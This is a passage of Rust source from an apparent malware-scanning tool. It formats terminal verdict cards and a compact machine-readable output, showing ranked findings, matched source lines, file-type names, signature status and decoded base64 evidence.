//! What the terminal result card says: the artifact's strongest rules beneath
//! the source lines they matched, and the cards of what it fetched. Also the
//! `--format tiny` writer.

use std::borrow::Cow;
use std::cell::OnceCell;
use std::collections::{HashMap, HashSet};
use std::io;
use std::path::Path;

use cleave::types::ENCODING_DELIMITER;
use cleave::{Criticality, FileAnalysis, Finding};
use fletch::fetch::FetchRecord;

use super::render_context::{Fetched, ReportIndex, fetched_subjects, registry_only};
use super::verdict::{trait_family, worst_first};
use super::{ARCHIVE_DELIMITER, MemberEvals, ScanResult, archive_leaf};
use crate::fetch::DependencyRegistry;
use crate::hopper::ReviewLabel;
use crate::interpret::{Interpretation, LlmGrade};
use crate::model::{Classification, Decision, Level};
use crate::output::card::{Card, Evidence, Line, MAX_NESTED, Trait, Verdict};
use crate::output::{self, BloomMark, Ink};
use crate::remote::Settled;

/// Write the `--format tiny` view (machine/LLM-facing, never colored): one
/// ML-verdict line — the gate, the model probability, matched false-positive
/// level — then the annotated code context.
pub(crate) fn write_tiny(out: &mut dyn io::Write, r: &ScanResult) -> io::Result<()> {
    let class = r.response_class();
    // The bloom flag rides the machine line as `bloom=known-bad|conflicted` — the
    // machine-readable analog of the terminal 🚩/🏴 (the JSON envelope is untouched).
    let bloom = r
        .bloom_mark
        .map_or_else(String::new, |m| format!(" bloom={}", m.tiny_str()));
    let fp_level = match (r.level, class) {
        // Benign is not always "fired nowhere": everything above the suspicious
        // ceiling (L3000) grades benign while still carrying the rung it fired
        // on, up to the grid max (L25000). Report that rung — dropping it hid
        // the whole loose tail from the LLM-facing render. A benign file that
        // fired at no level has nothing to report and keeps the bare line.
        (Level::At(lvl), _) => format!(" fp-level=L{lvl}"),
        (_, Classification::Benign) => String::new(),
        (Level::Clean, _) => " fp-level=L-1".to_string(),
        (Level::Manual, _) => " fp-level=-".to_string(),
    };
    writeln!(
        out,
        "scan {class} confidence={:.3}{fp_level}{bloom}",
        r.probability
    )?;
    if let Some(llm) = &r.interpretation {
        out.write_all(format_llm_line(llm, Ink::plain()).as_bytes())?;
    }
    out.write_all(r.rendered_context.as_bytes())
}

/// One-line LLM verdict, colored by the blended outcome. Shown under the ML
/// verdict in terminal output when `--llm` produced a result; `ink` is
/// [`Ink::plain`] for `--format tiny` (LLM-facing output is never colored).
fn format_llm_line(llm: &Interpretation, ink: Ink) -> String {
    let p = output::palette();
    let graded = match llm {
        Interpretation::Failed(failed) => {
            return format!(
                "llm {}  {}\n",
                ink.fg(p.suspicious, "error"),
                ink.fg(p.dim, &failed.error),
            );
        }
        Interpretation::Graded(graded) => graded,
    };
    let outcome = ink.fg_bold(
        output::class_color(graded.outcome),
        &graded.outcome.to_string(),
    );
    format!(
        "llm {} \u{2192} {outcome} blended={:.3}  {}\n",
        ink.fg(p.dim, graded.grade.as_str()),
        graded.blended,
        ink.fg(p.dim, &graded.interpretation),
    )
}

/// `text` from a sample on one card line: runs of whitespace (newlines and
/// tabs included) become one space, and every other character a terminal
/// would act on is shown escaped ([`output::tty_text`]), never dropped, so an
/// escape sequence or a bidi override in a name stays visible as evidence.
fn terminal_safe_text(text: &str) -> String {
    let collapsed = text.split_whitespace().collect::<Vec<_>>().join(" ");
    output::tty_text(&collapsed).into_owned()
}

fn terminal_identity_tokens(text: &str) -> Vec<String> {
    let mut normalized = String::with_capacity(text.len());
    for ch in text.chars() {
        if ch.is_alphanumeric() {
            normalized.extend(ch.to_lowercase());
        } else {
            normalized.push(' ');
        }
    }
    normalized.split_whitespace().map(str::to_owned).collect()
}

fn terminal_label_contains_identity(label: &str, identity: &str) -> bool {
    let label = Path::new(label)
        .file_name()
        .and_then(std::ffi::OsStr::to_str)
        .unwrap_or(label);
    let label = terminal_identity_tokens(label);
    let identity = terminal_identity_tokens(identity);
    !identity.is_empty()
        && label
            .windows(identity.len())
            .any(|candidate| candidate == identity.as_slice())
}

/// The provenance row a card can carry above its digest: what the registry
/// said about the artifact, from `--registry-map`. Empty for a scan of a file
/// nobody collected.
#[derive(Debug, Default)]
pub(super) struct CardProvenance {
    pub(super) registry: Option<String>,
}

/// What a terminal card says about the artifact besides its findings.
pub(super) struct CardHead<'a> {
    pub(super) decision: &'a Decision,
    /// The artifact's own reading, before any member or dependency raised it.
    pub(super) own: Classification,
    /// What a review ruled these bytes to be, when OpenHash said one did.
    pub(super) review: Option<ReviewLabel>,
    /// What OpenHash's word did to the verdict: its mark stands in place of a
    /// confidence.
    pub(super) settled: Option<Settled>,
    pub(super) interpretation: Option<&'a Interpretation>,
    /// OpenHash's reason, when no LLM interpretation was asked for, or when a
    /// review stands behind it.
    pub(super) openhash_reason: Option<&'a str>,
    /// Inline release-drift outcome when `--drift` ran on this artifact.
    pub(super) drift: Option<&'a crate::drift::ScanDrift>,
    /// What OpenHash holds for the things `citations` point at
    /// ([`crate::remote::referenced`]).
    pub(super) known: &'a HashMap<String, crate::corpus_precheck::Verdict>,
    /// The outside evidence OpenHash raised the verdict on, which no rule here
    /// produces: what the artifact points at, and who cites it.
    pub(super) citations: &'a [crate::hopper::Finding],
    pub(super) sha256: &'a str,
    pub(super) label: &'a str,
    pub(super) bloom_mark: Option<BloomMark>,
    pub(super) default_fpr: Option<u16>,
    pub(super) provenance: CardProvenance,
}

impl CardHead<'_> {
    /// Whether OpenHash's word leaves the artifact benign: a review or the
    /// filters cleared it, or its juror lowered it there.
    pub(super) fn cleared(&self) -> bool {
        self.settled.is_some() && self.decision.class == Classification::Benign
    }

    /// Whether OpenHash lowered the analysis here to benign: the card is then
    /// its heading, over a hostile rule if one fired.
    fn overruled(&self) -> bool {
        self.settled == Some(Settled::Lowered) && self.cleared()
    }

    /// The sentence that explains the verdict, when one does. An
    /// interpretation that graded the artifact below its verdict, or
    /// OpenHash's account of an artifact whose verdict rests on what it points
    /// at, describes something other than why the card reads as it does, and
    /// the evidence leads instead.
    fn said(&self) -> Option<&str> {
        // A reviewed artifact reads as the review describes it.
        if self.review.is_some()
            && let Some(reason) = self.openhash_reason
        {
            return Some(reason);
        }
        let drift_reason = self
            .drift
            .filter(|d| d.steered)
            .and_then(|d| d.reason.as_deref());
        match self.interpretation {
            Some(Interpretation::Graded(graded)) => {
                let read = match graded.grade {
                    LlmGrade::Benign => Classification::Benign,
                    LlmGrade::Suspicious => Classification::Suspicious,
                    LlmGrade::Hostile => Classification::Hostile,
                };
                (read >= self.decision.class)
                    .then_some(graded.interpretation.as_str())
                    .or(drift_reason)
            }
            Some(Interpretation::Failed(_)) => drift_reason,
            None => {
                drift_reason.or_else(|| self.openhash_reason.filter(|_| self.citations.is_empty()))
            }
        }
    }
}

/// Formats expected to carry a code signature, where being unsigned is itself
/// worth surfacing on a card.
const SIGNED_FORMATS: &[&str] = &["macho", "pe", "pkg_macos", "apk_android", "xpi", "crx"];

/// Human-readable names for [`filefacts::FileType`] labels, shown beside a
/// card's path (`Mach-O`, `ELF`, `VSIX`, `Python wheel`, …). Kept as a flat
/// table so `display_file_type` stays concise and easy to scan.
const FILE_TYPE_NAMES: &[(&str, &str)] = &[
    ("macho", "Mach-O"),
    ("elf", "ELF"),
    ("pe", "PE"),
    ("ne", "NE"),
    ("static_lib", "Static library"),
    ("java_class", "Java class"),
    ("python_bytecode", "Python bytecode"),
    ("rpyc", "Ren'Py script"),
    ("beam", "BEAM"),
    ("wasm", "WebAssembly"),
    ("dex", "DEX"),
    ("dos_com", "DOS COM"),
    ("shellcode", "Shellcode"),
    ("fat_boot_sector", "Boot sector"),
    ("whl", "Python wheel"),
    ("python_sdist", "Python sdist"),
    ("egg", "Python egg"),
    ("npm", "npm package"),
    ("crate", "Rust crate"),
    ("go_module", "Go module"),
    ("gem", "Ruby gem"),
    ("jar", "JAR"),
    ("vsix", "VSIX"),
    ("crx", "Chrome extension"),
    ("xpi", "Firefox add-on"),
    ("nupkg", "NuGet"),
    ("apk_android", "Android APK"),
    ("apk_alpine", "Alpine package"),
    ("ipa", "iOS app"),
    ("deb", "Debian package"),
    ("rpm", "RPM"),
    ("pkg_macos", "macOS pkg"),
    ("pkg_freebsd", "FreeBSD pkg"),
    ("pkg_arch", "Arch package"),
    ("xbps", "XBPS package"),
    ("snap", "Snap"),
    ("flatpak", "Flatpak"),
    ("gentoo_binpkg", "Gentoo package"),
    ("composer", "Composer"),
    ("hex", "Hex package"),
    ("pub", "Dart package"),
    ("cran", "CRAN package"),
    ("cpan", "CPAN package"),
    ("hackage", "Hackage package"),
    ("conda", "Conda package"),
    ("oci_image", "OCI image"),
    ("msi", "MSI"),
    ("dmg", "DMG"),
    ("asar", "ASAR"),
    ("phar", "PHAR"),
    ("zip", "ZIP"),
    ("tar", "TAR"),
    ("cpio", "CPIO"),
    ("tar.gz", "tar.gz"),
    ("tar.bz2", "tar.bz2"),
    ("tar.xz", "tar.xz"),
    ("tar.zst", "tar.zst"),
    ("gz", "gzip"),
    ("bz2", "bzip2"),
    ("xz", "xz"),
    ("lzma", "LZMA"),
    ("zst", "zstd"),
    ("deflate", "Deflate"),
    ("zlib", "zlib"),
    ("7z", "7-Zip"),
    ("rar", "RAR"),
    ("rpa", "Ren'Py archive"),
    ("cab", "CAB"),
    ("chm", "CHM"),
    ("iso", "ISO"),
    ("vhd", "VHD"),
    ("squashfs", "SquashFS"),
    ("shell", "Shell"),
    ("batch", "Batch"),
    ("jcl", "JCL"),
    ("vbs", "VBScript"),
    ("python", "Python"),
    ("javascript", "JavaScript"),
    ("typescript", "TypeScript"),
    ("go", "Go"),
    ("rust", "Rust"),
    ("java", "Java"),
    ("ruby", "Ruby"),
    ("php", "PHP"),
    ("perl", "Perl"),
    ("lua", "Lua"),
    ("csharp", "C#"),
    ("powershell", "PowerShell"),
    ("swift", "Swift"),
    ("objective_c", "Objective-C"),
    ("groovy", "Groovy"),
    ("scala", "Scala"),
    ("kotlin", "Kotlin"),
    ("zig", "Zig"),
    ("elixir", "Elixir"),
    ("clojure", "Clojure"),
    ("c", "C"),
    ("applescript", "AppleScript"),
    ("jsp", "JSP"),
    ("asp", "ASP"),
    ("cfml", "CFML"),
    ("mirc", "mIRC"),
    ("ircii", "ircII"),
    ("package.json", "package.json"),
    ("package-lock.json", "package-lock.json"),
    ("vsix_manifest", "VSIX manifest"),
    ("chrome_manifest", "Chrome manifest"),
    ("cargo.toml", "Cargo.toml"),
    ("cargo.lock", "Cargo.lock"),
    ("requirements.txt", "requirements.txt"),
    ("poetry.lock", "poetry.lock"),
    ("pipfile.lock", "Pipfile.lock"),
    ("gemfile.lock", "Gemfile.lock"),
    ("composer.lock", "composer.lock"),
    ("yarn.lock", "yarn.lock"),
    ("pnpm-lock.yaml", "pnpm-lock.yaml"),
    ("pyproject.toml", "pyproject.toml"),
    ("composer.json", "composer.json"),
    ("json", "JSON"),
    ("gyp", "node-gyp"),
    ("github_actions", "GitHub Actions"),
    ("systemd_service", "systemd unit"),
    ("desktop_entry", "Desktop entry"),
    ("xml", "XML"),
    ("yaml", "YAML"),
    ("pkg_info", "Python metadata"),
    ("src_info", "Arch SRCINFO"),
    ("registry", "Registry metadata"),
    ("reg", "Windows registry"),
    ("go.mod", "go.mod"),
    ("go.sum", "go.sum"),
    ("plist", "plist"),
    ("nib", "NIB"),
    ("pbxproj", "Xcode project"),
    ("cmake", "CMake"),
    ("makefile", "Makefile"),
    ("dockerfile", "Dockerfile"),
    ("rtf", "RTF"),
    ("ole_doc", "Office document"),
    ("ooxml", "Office document"),
    ("odf", "OpenDocument"),
    ("lnk", "Windows shortcut"),
    ("pdf", "PDF"),
    ("html", "HTML"),
    ("tex", "TeX"),
    ("yara", "YARA"),
    ("postscript", "PostScript"),
    ("ics", "iCalendar"),
    ("vcf", "vCard"),
    ("markdown", "Markdown"),
    ("jpeg", "JPEG"),
    ("png", "PNG"),
    ("tiff", "TIFF"),
    ("avif", "AVIF"),
    ("gif", "GIF"),
    ("bmp", "BMP"),
    ("webp", "WebP"),
    ("ico", "ICO"),
    ("ani", "ANI"),
    ("svg", "SVG"),
    ("wav", "WAV"),
    ("aiff", "AIFF"),
    ("mp3", "MP3"),
    ("mp4", "MP4"),
    ("font", "Font"),
    ("pickle", "Python pickle"),
    ("nrbf", ".NET NRBF"),
    ("gguf", "GGUF"),
    ("image4_trustcache", "Image4 trust cache"),
    ("pgp_signature", "PGP signature"),
    ("certificate_signature", "Certificate signature"),
    ("text", "Text"),
    ("data", "Data"),
];

/// A [`filefacts::FileType`] label as a card shows it (`Mach-O`, `ELF`,
/// `VSIX`, `Python wheel`). Empty for `unknown` or an empty label.
pub(crate) fn display_file_type(file_type: &str) -> Cow<'_, str> {
    let trimmed = file_type.trim();
    if trimmed.is_empty() || trimmed.eq_ignore_ascii_case("unknown") {
        return Cow::Borrowed("");
    }
    if let Some(&(_, name)) = FILE_TYPE_NAMES.iter().find(|&&(label, _)| label == trimmed) {
        return Cow::Borrowed(name);
    }
    if trimmed.contains('_') {
        Cow::Owned(trimmed.replace('_', " "))
    } else {
        Cow::Borrowed(trimmed)
    }
}

/// Whether `file_type` can produce an embedded [`filefacts::Identity`] claim
/// or signature. Skipping full `filefacts` extraction on source scripts and
/// plain data keeps remote-card rendering fast while still showing their
/// detected file type.
const fn may_carry_identity(file_type: filefacts::FileType) -> bool {
    use filefacts::FileType as F;
    matches!(
        file_type,
        F::MachO
            | F::Pe
            | F::Elf
            | F::Vsix
            | F::VsixManifest
            | F::Xpi
            | F::Nupkg
            | F::Whl
            | F::Jar
            | F::Gem
            | F::Npm
            | F::PackageJson
            | F::Crate
            | F::PythonSdist
            | F::OciImage
            | F::Crx
            | F::Ooxml
            | F::OleDoc
            | F::Msi
            | F::Pdf
            | F::Rtf
            | F::Png
            | F::Lnk
            | F::Cab
            | F::Rar
            | F::ApkAlpine
            | F::ApkAndroid
            | F::Iso
            | F::Dmg
            | F::PkgMacos
            | F::Tar
            | F::TarGz
            | F::TarBz2
            | F::TarXz
            | F::TarZst
            | F::Zip
            | F::Rpm
            | F::Deb
            | F::Php
    )
}

/// What the card claims this artifact *is*, beside its name: an identity
/// cleave read out of the bytes themselves, and who signed it
/// (`AppleMediaServicesKit 2025.2.1 · signed by Apple Inc.`).
fn terminal_identity_summary(root: &FileAnalysis, label: &str) -> Option<String> {
    artifact_identity_summary(root.identity.as_ref(), &root.file_type, label)
}

/// Format an artifact's claimed identity and signature status for a card's
/// title line, shared by local analyses and OpenHash verdicts alike.
///
/// Works even when `identity` is `None` (which cleave emits when a file has
/// no claims and no signature) so formats expected to be signed still surface
/// `unsigned`.
pub(crate) fn artifact_identity_summary(
    identity: Option<&filefacts::Identity>,
    file_type: &str,
    label: &str,
) -> Option<String> {
    let signed = terminal_signature(identity, file_type);
    let Some(identity) = identity else {
        return signed;
    };
    fn embedded(claim: Option<&filefacts::Claim>) -> Option<&filefacts::Claim> {
        claim.filter(|c| c.source != "file.basename" && !c.value.trim().is_empty())
    }
    let with_version = |base: &str| {
        let mut out = base.to_owned();
        if let Some(version) = embedded(identity.version.as_ref()) {
            out.push(' ');
            out.push_str(short_version(&version.value));
        }
        out
    };
    let (what, title) = if let Some(claim) = embedded(identity.title.as_ref()) {
        (claim.value.clone(), true)
    } else if let Some(claim) = embedded(identity.name.as_ref()) {
        // Mach-O derives `name` as the dot-tail of `macho.code_signature.identifier`;
        // prefer the full bundle identifier when that was the only source.
        let base = if claim.source == "macho.code_signature.identifier"
            && let Some(ident) = embedded(identity.identifier.as_ref())
        {
            ident.value.as_str()
        } else {
            claim.value.as_str()
        };
        (with_version(base), false)
    } else if let Some(claim) = embedded(identity.identifier.as_ref()) {
        (with_version(&claim.value), false)
    } else if let Some(claim) = embedded(identity.project.as_ref()) {
        (with_version(&claim.value), false)
    } else {
        (String::new(), false)
    };
    let what = terminal_safe_text(&what);

    // Who stands behind it. A signature is said whenever the format carries
    // one, absent included: identity a signature vouches for and identity a
    // file merely claims read differently. A claimed company, author, or
    // publisher the signature does not already name stays beside it, as a claim.
    let signer = identity.signer.as_ref().and_then(|signer| {
        signer
            .organization
            .as_deref()
            .or(signer.common_name.as_deref())
    });
    let author = primary_author(&identity.authors);
    let publisher = identity
        .team_id
        .as_ref()
        .filter(|claim| signed.is_none() && claim.source != "macho.code_signature.team_id")
        .map(|claim| claim.value.as_str());
    let claimed = identity
        .organization
        .as_ref()
        .map(|c| c.value.as_str())
        .or(author)
        .or(publisher)
        .or_else(|| identity.producer.as_ref().map(|c| c.value.as_str()))
        .map(terminal_safe_text)
        .filter(|d| !d.is_empty() && !d.eq_ignore_ascii_case(&what))
        .filter(|d| signed.is_none() || signer.is_none_or(|s| !d.eq_ignore_ascii_case(s)));
    let detail = match (claimed, signed) {
        (Some(claimed), Some(signed)) => Some(format!("claims {claimed} \u{b7} {signed}")),
        (claimed, signed) => claimed.or(signed),
    };

    // A package name/version already spelled by its filename contributes
    // nothing. Compare semantic tokens so archive punctuation and suffixes do
    // not defeat the check (`nordpass 1.0.2` == `nordpass-1.0.2.tgz`). A
    // document title or identity carrying producer/author/signature information
    // still earns its place because it adds a useful claim about the artifact.
    if !title && detail.is_none() && terminal_label_contains_identity(label, &what) {
        return None;
    }

    let what = if title {
        format!("\u{201c}{what}\u{201d}")
    } else {
        what
    };
    match (what.is_empty(), detail) {
        (true, None) => None,
        (true, Some(detail)) => Some(detail),
        (false, Some(detail)) => Some(format!("{what} \u{b7} {detail}")),
        (false, None) => Some(what),
    }
}

/// The primary claimed author/maintainer/owner from `authors`, skipping
/// `PartyRole::Builder` (POSIX tar member usernames, which are filesystem
/// artifacts rather than claimed publisher identities).
fn primary_author(authors: &[filefacts::Party]) -> Option<&str> {
    use filefacts::PartyRole;
    fn display(party: &filefacts::Party) -> Option<&str> {
        party
            .name
            .as_deref()
            .or(party.email.as_deref())
            .map(str::trim)
            .filter(|text| !text.is_empty())
    }
    authors
        .iter()
        .filter(|party| {
            matches!(
                party.role,
                PartyRole::Author | PartyRole::Maintainer | PartyRole::Owner | PartyRole::Packager
            )
        })
        .find_map(display)
        .or_else(|| {
            authors
                .iter()
                .filter(|party| party.role != PartyRole::Builder)
                .find_map(display)
        })
}

/// How an artifact is signed, in words: by whom when a signature verified, and
/// plainly `unsigned` when the format carries signatures and this one has
/// none. `None` for formats that are not code-signed, where silence is not a
/// finding.
fn terminal_signature(identity: Option<&filefacts::Identity>, file_type: &str) -> Option<String> {
    use filefacts::Trust;
    let trust = identity.map_or(Trust::Unsigned, |id| id.trust);
    let signer = identity
        .and_then(|id| id.signer.as_ref())
        .and_then(|signer| {
            signer
                .organization
                .as_deref()
                .or(signer.common_name.as_deref())
        })
        .map(terminal_safe_text)
        .filter(|signer| !signer.is_empty());
    let by = |phrase: &str| match &signer {
        Some(signer) => format!("{phrase} by {signer}"),
        None => phrase.to_owned(),
    };
    Some(match trust {
        Trust::Unsigned if SIGNED_FORMATS.contains(&file_type) => "unsigned".to_owned(),
        Trust::Unsigned => return None,
        Trust::AdHoc => "ad-hoc signed".to_owned(),
        Trust::SelfSigned => by("self-signed"),
        Trust::CaSigned | Trust::DeveloperId | Trust::Platform | Trust::System => by("signed"),
        // Unverified, and any tier this build does not know: a signature is
        // there, and nothing more is claimed for it.
        _ => by("unverified signature"),
    })
}

/// A version without the zero components a build stamps past the third
/// (`2025.2.1.0.0` reads `2025.2.1`).
fn short_version(version: &str) -> &str {
    let mut short = version;
    while short.matches('.').count() > 2
        && let Some(rest) = short.strip_suffix(".0")
    {
        short = rest;
    }
    short
}

/// A file's name as a location names it: the last component of its path
/// inside the artifact.
fn terminal_finding_path(path: &str) -> String {
    let path = collapse_decoded_dup(path);
    let path = path
        .split_once(ENCODING_DELIMITER)
        .map_or(&*path, |(file, _)| file);
    let leaf = archive_leaf(path);
    let name = leaf.rsplit('/').next().unwrap_or(leaf);
    terminal_safe_text(name)
}

/// The source line holding byte `offset` of `file`, when one of its context
/// windows covers that byte and knows its line.
fn context_line_at(file: &FileAnalysis, offset: u64) -> Option<u64> {
    source_line(file, Anchor::Byte(offset))?.number
}

/// Whether a finding belongs to the file that lists it.
///
/// `src` alone is not the test. It marks an *inherited copy* — the finding was
/// located in a member below and that member will report it — but a cross-file
/// composite carries source provenance too (`composite_sources` records the
/// members it drew from) while being native to no member at all: it exists only
/// on the container. Filtering on `src.is_none()` alone would drop every
/// container-scope conclusion from the card while the JSON keeps it. cleave's
/// `select_ids` and `compact.rs` draw the same distinction.
fn finding_is_native(file: &FileAnalysis, finding: &Finding) -> bool {
    finding.src.is_none() || file.composite_sources.contains_key(finding.id.as_str())
}

/// Most rules a card shows: enough to see what the artifact does, few
/// enough to read.
const MAX_TRAITS: usize = 3;

/// Most source lines shown beneath one rule.
const MAX_LINES: usize = 3;

/// Most files named for a verdict that no rule shown explains.
const MAX_FLAGGED: usize = 3;

/// Every finding of `files` at `floor` or above that is the file's own,
/// strongest first: a finding native at several depths counts where it sits
/// deepest, the member it really fired in. Among equals, shallower layers
/// lead (a CHM-level dropper conclusion summarizes its embedded HTML
/// primitive), then the more confident.
fn ranked<'a>(
    files: &[&'a FileAnalysis],
    floor: Criticality,
) -> Vec<(&'a FileAnalysis, &'a Finding)> {
    let mut deepest: HashMap<&str, u32> = HashMap::new();
    for file in files {
        for finding in file.findings.iter().filter(|f| finding_is_native(file, f)) {
            deepest
                .entry(finding.id.as_str())
                .and_modify(|depth| *depth = (*depth).max(file.depth))
                .or_insert(file.depth);
        }
    }
    let mut ranked: Vec<(&FileAnalysis, &Finding)> = files
        .iter()
        .flat_map(|&file| {
            let deepest = &deepest;
            file.findings.iter().filter_map(move |finding| {
                (finding_is_native(file, finding)
                    && finding.crit >= floor
                    && deepest.get(finding.id.as_str()) == Some(&file.depth))
                .then_some((file, finding))
            })
        })
        .collect();
    ranked.sort_by(|(file_a, a), (file_b, b)| {
        b.crit
            .rank()
            .cmp(&a.crit.rank())
            .then_with(|| file_a.depth.cmp(&file_b.depth))
            .then_with(|| b.conf.total_cmp(&a.conf))
    });
    ranked
}

/// The (at most [`MAX_TRAITS`]) findings a card shows, out of `ranked`:
/// within one severity, one from each behavioral family before another from
/// any, and never a weaker tier ahead of an available stronger one.
fn strongest<'a>(
    ranked: &[(&'a FileAnalysis, &'a Finding)],
) -> Vec<(&'a FileAnalysis, &'a Finding)> {
    let mut selected = Vec::with_capacity(MAX_TRAITS);
    let mut seen_ids = HashSet::new();
    let mut seen_families = HashSet::new();
    for criticality in [Criticality::Hostile, Criticality::Suspicious] {
        for diversify in [true, false] {
            for &(file, finding) in ranked {
                let full_id = finding.id.as_str();
                let base_id = crate::features::trait_path(full_id);
                let family = trait_family(full_id);
                if finding.crit != criticality
                    || seen_ids.contains(base_id)
                    || (diversify && seen_families.contains(family))
                {
                    continue;
                }
                seen_ids.insert(base_id);
                seen_families.insert(family);
                selected.push((file, finding));
                if selected.len() == MAX_TRAITS {
                    return selected;
                }
            }
        }
    }
    selected
}

/// A finding in a sentence: the rule's own, or its name in words.
fn described(finding: &Finding) -> String {
    if finding.desc.is_empty() {
        let base_id = crate::features::trait_path(finding.id.as_str());
        return base_id
            .rsplit('/')
            .next()
            .unwrap_or(base_id)
            .replace('-', " ");
    }
    terminal_safe_text(finding.desc.as_str())
}

/// The evidence a card shows for the artifact whose files are `files` (the
/// first is its root): its strongest rules at `floor` or above, each beneath
/// the lines it matched, grouped under the file that holds them; a line is
/// shown once, with the first rule that matched it, and a rule that matched
/// only lines already shown is left out.
fn evidence(files: &[&FileAnalysis], floor: Criticality) -> Vec<Evidence> {
    let Some(root) = files.first().copied() else {
        return Vec::new();
    };
    let by_id: HashMap<u32, &FileAnalysis> = files.iter().map(|f| (f.id, *f)).collect();
    let ranked = ranked(files, floor);
    let mut shown: Vec<Evidence> = Vec::new();
    for (file, finding) in strongest(&ranked) {
        let (home, lines) = matched_lines(&by_id, files, file, finding);
        let mut found = Trait {
            lines,
            description: described(finding),
            criticality: finding.crit,
        };
        let path = evidence_path(root, &home.path);
        match shown.iter_mut().find(|e| e.path == path) {
            // A line shows the first rule that matched it: a rule whose
            // lines are all shown already adds nothing to read.
            Some(evidence) => {
                let seen: Vec<&Line> = evidence.traits.iter().flat_map(|t| &t.lines).collect();
                let placed = !found.lines.is_empty();
                found.lines.retain(|line| !seen.contains(&line));
                if placed && found.lines.is_empty() {
                    continue;
                }
                evidence.traits.push(found);
            }
            None => shown.push(Evidence {
                path,
                traits: vec![found],
            }),
        }
    }
    shown
}

/// A file's path inside the artifact `root`, as a card heads its evidence:
/// empty for the root itself, and a region decoded out of a file is shown
/// under that file.
fn evidence_path(root: &FileAnalysis, path: &str) -> String {
    let path = collapse_decoded_dup(path);
    let file = path
        .split_once(ENCODING_DELIMITER)
        .map_or(&*path, |(file, _)| file);
    let inside = file
        .strip_prefix(root.path.as_str())
        .or_else(|| file.split_once(ARCHIVE_DELIMITER).map(|(_, inside)| inside))
        .unwrap_or_default();
    let inside = inside.strip_prefix(ARCHIVE_DELIMITER).unwrap_or(inside);
    terminal_safe_text(&inside.replace(ARCHIVE_DELIMITER, "/"))
}

/// A place in a file: a byte, or a line.
#[derive(Debug, Clone, Copy)]
enum Anchor {
    Byte(u64),
    Line(u64),
}

/// Where `finding`, listed on `file`, matched: the file to show it under,
/// and up to [`MAX_LINES`] of the lines it matched there. A composite reads
/// from the member its legs point at; when that shows nothing, or for any
/// other rule, from the finding's own spans, and failing those from where
/// cleave placed its note. A rule that fired in a decoded region gives each
/// decoded line it matched, the first beside the encoded line it came out of.
fn matched_lines<'a>(
    by_id: &HashMap<u32, &'a FileAnalysis>,
    files: &[&'a FileAnalysis],
    file: &'a FileAnalysis,
    finding: &Finding,
) -> (&'a FileAnalysis, Vec<Line>) {
    let legs = file
        .composite_sources
        .get(finding.id.as_str())
        .map_or(&[][..], Vec::as_slice);
    let own = |offsets: Vec<u64>| -> Vec<(u32, Anchor)> {
        offsets
            .into_iter()
            .map(|offset| (file.id, Anchor::Byte(offset)))
            .collect()
    };
    let sources: [&dyn Fn() -> Vec<(u32, Anchor)>; 3] = [
        &|| {
            legs.iter()
                .filter_map(|leg| {
                    let at = leg
                        .offset
                        .map(Anchor::Byte)
                        .or(leg.line.map(Anchor::Line))?;
                    Some((leg.file, at))
                })
                .collect()
        },
        &|| {
            own(cleave::types::finding_spans(finding)
                .iter()
                .map(|span| span[0])
                .collect())
        },
        &|| {
            own(cleave::context::notes(&file.findings, &file.context)
                .iter()
                .flatten()
                .filter(|note| note.id.as_str() == finding.id.as_str())
                .map(|note| note.off)
                .collect())
        },
    ];
    // A composite with nothing to show still belongs to the member it drew
    // from, not to the container that lists it.
    let fallback = legs
        .first()
        .and_then(|leg| by_id.get(&leg.file).copied())
        .unwrap_or(file);
    sources
        .iter()
        .map(|anchors| lines_at(by_id, files, &anchors()))
        .find(|(_, lines)| !lines.is_empty())
        .map_or((fallback, Vec::new()), |(home, lines)| {
            (home.unwrap_or(fallback), lines)
        })
}

/// The lines at `anchors`, read from the file the first of them is in: the
/// first [`MAX_LINES`] places as cleave ordered them, then in reading order.
fn lines_at<'a>(
    by_id: &HashMap<u32, &'a FileAnalysis>,
    files: &[&'a FileAnalysis],
    anchors: &[(u32, Anchor)],
) -> (Option<&'a FileAnalysis>, Vec<Line>) {
    let Some(home) = anchors.first().and_then(|(id, _)| by_id.get(id).copied()) else {
        return (None, Vec::new());
    };
    let mut lines: Vec<Line> = Vec::with_capacity(MAX_LINES);
    for line in anchors
        .iter()
        .filter(|(id, _)| *id == home.id)
        .filter_map(|(_, at)| source_line(home, *at))
    {
        let place = (line.number, line.offset);
        if lines.len() < MAX_LINES && lines.iter().all(|seen| (seen.number, seen.offset) != place) {
            lines.push(line);
        }
    }
    lines.sort_by_key(|line| (line.number, line.offset));

    let path = collapse_decoded_dup(&home.path);
    let Some((parent, region)) = path.rsplit_once(ENCODING_DELIMITER) else {
        // A rule that matched text still in its encoding is read beside
        // what that text says.
        for line in lines.iter_mut().filter(|line| line.number.is_some()) {
            line.decoded = decoded_literal(&line.text);
        }
        return (Some(home), lines);
    };
    // `encoding@offset`: where in the parent the region was decoded from.
    let mut encoded = cleave::types::leaf_step(region).and_then(|(_, offset)| {
        let parent = files.iter().find(|f| f.path == parent)?;
        source_line(parent, Anchor::Byte(offset))
    });
    let lines = lines
        .into_iter()
        .map(|line| {
            let encoded = encoded.take().unwrap_or_default();
            Line {
                number: encoded.number,
                text: encoded.text,
                decoded: Some(line.text),
                focus: line.focus,
                offset: None,
            }
        })
        .collect();
    (Some(home), lines)
}

/// What the base64 in `line` says, when it holds a long run of it that
/// decodes to text: UTF-8, or the UTF-16 an encoded PowerShell command is
/// written in. Whitespace is closed up as it is for a source line. `None`
/// for a line that is not base64, or whose base64 is not text.
fn decoded_literal(line: &str) -> Option<String> {
    use base64::Engine as _;
    /// Shorter runs are words and identifiers far more often than payloads.
    const MIN_RUN: usize = 40;
    let run = line
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '+' || c == '/'))
        .max_by_key(|run| run.len())
        .filter(|run| run.len() >= MIN_RUN)?;
    // The run as written; failing that its whole groups, which is what is
    // left of one the row's reach cut short.
    let decode = |text: &str| {
        base64::engine::general_purpose::STANDARD_NO_PAD
            .decode(text)
            .ok()
    };
    let bytes = decode(run).or_else(|| decode(run.get(..run.len() - run.len() % 4)?))?;
    // Mostly-zero high bytes: little-endian UTF-16 of mostly ASCII text.
    let (pairs, rest) = bytes.as_chunks::<2>();
    let wide =
        rest.is_empty() && pairs.iter().filter(|[_, high]| *high == 0).count() * 2 > pairs.len();
    let text = if wide {
        char::decode_utf16(pairs.iter().map(|pair| u16::from_le_bytes(*pair)))
            .collect::<Result<String, _>>()
            .ok()?
    } else {
        String::from_utf8(bytes).ok()?
    };
    if text.chars().any(|c| c.is_control() && !c.is_whitespace()) {
        return None;
    }
